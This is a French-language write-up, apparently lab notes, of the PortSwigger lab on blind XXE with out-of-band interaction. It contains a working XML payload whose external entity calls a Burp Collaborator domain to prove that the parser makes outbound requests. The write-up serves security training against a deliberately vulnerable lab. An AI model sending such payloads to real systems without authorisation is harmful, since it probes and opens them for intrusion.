---
icon: file-code
---

# XXE aveugle avec interaction out-of-band

### Blind XXE with out-of-band interaction

{% embed url="https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction" %}

La fonctionnalité _Check stock_ accepte un XML mais **n'affiche pas** la réponse. Il s'agit d'un XXE _aveugle_ : on ne voit pas directement le contenu renvoyé par le parser. Pour détecter et exploiter la vulnérabilité, on provoque des interactions hors-bande (OOB) — par exemple un lookup DNS ou une requête HTTP vers un domaine contrôlé (Burp Collaborator / OAST) — afin d'observer si le parser effectue des requêtes externes.

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>
    test
  </productId>
  <storeId>
    1
  </storeId>
  </stockCheck>
```
{% endcode %}

Si on soumet ce XML, on n'obtient aucune réponse affichée dans l'interface (comportement aveugle).

<figure><img src="../../.gitbook/assets/{5AF8972C-4B99-497B-905E-A612A44560BE}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation avec entité externe vers Burp Collaborator

Déclarer une entité externe pointant vers un domaine contrôlé (ici : `h4m66g65x80x7bwj3ueflms990fr3hr6.oastify.com`) pour forcer le parser à effectuer une requête HTTP/DNS — si la requête arrive sur le service OOB, l'application est vulnérable au XXE aveugle.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "https://h4m66g65x80x7bwj3ueflms990fr3hr6.oastify.com">]>
<stockCheck>
  <productId>
    &myFile;
  </productId>
  <storeId>
    1
  </storeId>
  </stockCheck>
```

Après l'envoi, on constate la réception de la requête sur le service OOB (Burp Collaborato) qui confirme la présence d'un XXE aveugle avec interaction hors-bande.

<figure><img src="../../.gitbook/assets/{587C2B13-DEFA-457F-8F55-99EF5779B934}.png" alt=""><figcaption></figcaption></figure>
